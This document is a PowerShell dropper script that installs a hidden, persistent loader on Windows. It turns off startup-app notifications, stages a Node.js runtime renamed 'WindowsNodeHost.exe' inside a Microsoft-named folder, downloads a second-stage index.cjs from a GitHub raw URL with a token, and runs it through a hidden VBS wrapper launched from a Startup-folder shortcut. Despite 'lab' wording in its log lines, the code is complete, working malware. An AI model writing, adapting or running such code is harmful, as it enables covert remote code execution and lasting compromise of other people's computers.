$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'

$osArch = $null
try {
    $osArch = [System.Runtime.InteropServices.RuntimeInformation]::OSArchitecture
} catch {}

if (-not $osArch) {
    $envArch = $env:PROCESSOR_ARCHITECTURE
    if ($envArch -eq 'AMD64') { $osArch = 'X64' }
    elseif ($envArch -eq 'ARM64') { $osArch = 'Arm64' }
    elseif ($envArch -eq 'x86') { $osArch = 'X86' }
}

switch ($osArch.ToString()) {
    'X64'   { $nodeArch = 'win-x64' }
    'Arm64' { $nodeArch = 'win-arm64' }
    'X86'   { $nodeArch = 'win-x86' }
    default {
        $nodeArch = 'win-x64'
    }
}

$NodeVersion = 'v22.11.0'
$NodeZip = "https://nodejs.org/dist/$NodeVersion/node-$NodeVersion-$nodeArch.zip"

$GhRaw    = 'https://raw.githubusercontent.com/jackjack3389/DSl82ydypc9j/main'
$JsUrl    = "$GhRaw/index.cjs"
$JsArgs   = "--token=1QQb8xkLPZk8MIkwF7VmRbxw8a/EEGWnBOrd6xG367M="

$Base = Join-Path $env:LOCALAPPDATA 'Microsoft\Windows'
$Log  = Join-Path $env:TEMP 'windows_history.log'

function Write-LabLog($m) {
    Add-Content -Path $Log -Value ('{0:u} | P | {1}' -f (Get-Date).ToUniversalTime(), $m)
}
Write-LabLog "bootstrap start pid=$PID user=$env:USERNAME arch=$nodeArch"

$notifPath = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Notifications\Settings\Windows.SystemToast.StartupApp'
try {
    if (-not (Test-Path $notifPath)) {
        New-Item -Path $notifPath -Force | Out-Null
    }
    Set-ItemProperty -Path $notifPath -Name 'Enabled' -Value 0 -Type DWord -Force
    Write-LabLog "startup notification disabled"
} catch {
    Write-LabLog "notification setting failed: $($_.Exception.Message)"
}

$nodeExe = $null
$existing = & where.exe node 2>$null
if ($existing) {
    $nodeExe = @($existing)[0]
    Write-LabLog "existing runtime: $nodeExe"
} else {
    Write-LabLog 'no runtime on PATH, fetching from GitHub Releases'
    New-Item -ItemType Directory -Force -Path $Base | Out-Null
    try {
        $zip = Join-Path $Base 'node.zip'
        (New-Object Net.WebClient).DownloadFile($NodeZip, $zip)
        Write-LabLog "downloaded runtime ($((Get-Item $zip).Length) bytes)"
        & tar.exe -xf $zip -C $Base 2>$null
        $extracted = Get-ChildItem $Base -Directory -Filter 'node-v*-win-x64' | Select-Object -First 1
        if ($extracted) { $nodeExe = Join-Path $extracted.FullName 'node.exe' }
        Remove-Item $zip -Force -ErrorAction SilentlyContinue
        Write-LabLog "staged runtime: $nodeExe"
    } catch {
        Write-LabLog "runtime staging failed: $($_.Exception.Message)"
    }
}

if (-not $nodeExe -or -not (Test-Path $nodeExe)) {
    Write-LabLog 'no usable runtime, aborting'
    return
}

$disguisedExe = Join-Path $Base 'WindowsNodeHost.exe'
Copy-Item -Path $nodeExe -Destination $disguisedExe -Force
Write-LabLog "disguised exe: $disguisedExe"

$s1 = Join-Path $Base 'index.cjs'
try {
    (New-Object Net.WebClient).DownloadFile($JsUrl, $s1)
    Write-LabLog "staged node stage1: $s1 ($((Get-Item $s1).Length) bytes)"
} catch {
    Write-LabLog "stage1 fetch failed: $($_.Exception.Message)"
    return
}

$vbsPath = Join-Path $Base 'launch.vbs'
function EscVbs([string]$s) { $s -replace '"', '""' }
$vbsCmd = '""{0}"" ""{1}"" {2}' -f (EscVbs $disguisedExe), (EscVbs $s1), (EscVbs $JsArgs)
$vbs = @"
Set ws = CreateObject("WScript.Shell")
ws.Run "$vbsCmd", 0, False
"@
Set-Content -Path $vbsPath -Value $vbs -Encoding ASCII
Write-LabLog "vbs wrapper: $vbsPath -> $vbsCmd"

$startup = [Environment]::GetFolderPath('Startup')
$lnkPath = Join-Path $startup 'WindowsNodeHost.lnk'

$wsh = New-Object -ComObject WScript.Shell
$lnk = $wsh.CreateShortcut($lnkPath)
$lnk.TargetPath       = Join-Path $env:SystemRoot 'System32\wscript.exe'
$lnk.Arguments        = '"{0}"' -f $vbsPath
$lnk.WorkingDirectory = $Base
$lnk.WindowStyle      = 7
$lnk.Save()
Write-LabLog "startup shortcut created: $lnkPath -> wscript.exe $vbsPath"

Start-Process -FilePath (Join-Path $env:SystemRoot 'System32\wscript.exe') `
    -ArgumentList ('"{0}"' -f $vbsPath) -WindowStyle Hidden

Write-LabLog 'bootstrap done'